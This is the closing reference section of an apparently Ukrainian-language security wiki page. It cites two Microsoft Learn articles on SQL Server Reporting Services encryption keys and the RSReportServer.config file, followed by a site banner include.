- [14] [Microsoft Learn — Зберігання зашифрованих даних сервера звітів](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn — файл конфігурації RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
